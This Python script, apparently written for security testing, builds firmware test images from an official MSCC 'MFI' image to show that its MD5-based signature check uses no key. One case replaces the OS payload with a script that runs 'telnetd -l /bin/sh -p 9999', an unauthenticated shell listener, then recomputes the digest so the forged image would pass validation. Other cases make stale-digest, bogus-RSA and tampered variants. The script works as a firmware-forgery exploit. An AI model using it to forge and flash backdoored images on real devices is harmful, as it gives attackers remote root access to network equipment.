"""Build the test MFI images from the official one (read-only source)."""
import sys, hashlib, struct, lzma, os, random
F, outdir = sys.argv[1], sys.argv[2]
d = open(F, 'rb').read()
BASE, ISZ = 0xD80, 0x256388
img = bytearray(d[BASE:BASE + ISZ])
assert img[:8] == bytes.fromhex('ded5d4ed4d4c7b98')
def md5_image(im):
    """MD5 exactly as mscc_vimage_validate computes it: image with the signature
    bytes (sig_ptr..sig_ptr+sig_len) replaced by zeros, up to hdr.image_size."""
    size = struct.unpack_from('<I', im, 0x10)[0]
    off = 0x5c                      # signature TLV
    t, l, v = struct.unpack_from('<III', im, off)
    assert t == 1
    sig_ptr = off + 12
    m = hashlib.md5()
    m.update(im[:sig_ptr]); m.update(b'\0' * v); m.update(im[sig_ptr + v:size])
    return m.digest()
def put_sig(im, digest):
    im[0x68:0x78] = digest
def dump(name, im):
    p = os.path.join(outdir, name)
    open(p, 'wb').write(im)
    print("%-36s %8d bytes  sig=%s" % (name, len(im), im[0x68:0x78].hex()))
# case 0: official image, untouched
assert md5_image(img) == bytes(img[0x68:0x78])
dump('case0_official.bin', img)
# case 1: forged - main OS payload (TLV type 0) replaced by attacker content, MD5 recomputed, no key used
tlv0_off = 0x7c
t, l, v = struct.unpack_from('<III', img, tlv0_off)
assert t == 0 and v == 0x220d04
payload = b"#!/bin/sh\n# ATTACKER-CONTROLLED OS IMAGE (replaces the 2.19 MB vendor payload)\ntelnetd -l /bin/sh -p 9999 &\n" * 8
xz = lzma.compress(payload, format=lzma.FORMAT_XZ, check=lzma.CHECK_CRC32)
rest = img[tlv0_off + 8 + v:]          # TLVs 2..5 unchanged
forged = bytearray(img[:tlv0_off]) + struct.pack('<III', 0, len(xz) + 8, len(xz)) + xz + rest
struct.pack_into('<I', forged, 0x10, len(forged))
put_sig(forged, md5_image(forged))
dump('case1_forged.bin', forged)
# case 2: same forged image but the digest is NOT recomputed (stale official digest)
stale = bytearray(forged)
put_sig(stale, bytes(img[0x68:0x78]))
dump('case2_forged_stale_digest.bin', stale)
# case 3: official image re-declared as signature_type 2 (RSA-SHA256) with a bogus 256-byte signature
t2 = bytearray(img[:0x5c])
struct.pack_into('<I', t2, 0x58, 2)           # signature_type = 2
random.seed(1)
sig = bytes(random.getrandbits(8) for _ in range(0x100))
tlv1 = struct.pack('<III', 1, 0x110, 0x100) + sig
t2 += tlv1
body = img[0x5c + 0x20:]                      # TLVs 0..5
t2 += body
struct.pack_into('<I', t2, 0x10, len(t2))
dump('case3_type2_rsa.bin', t2)
# case 4: official image, one payload byte flipped, digest left unchanged
tam = bytearray(img)
tam[0x100000] ^= 0xff
dump('case4_official_tampered.bin', tam)
print("official digest recomputed OK (keyless MD5)")
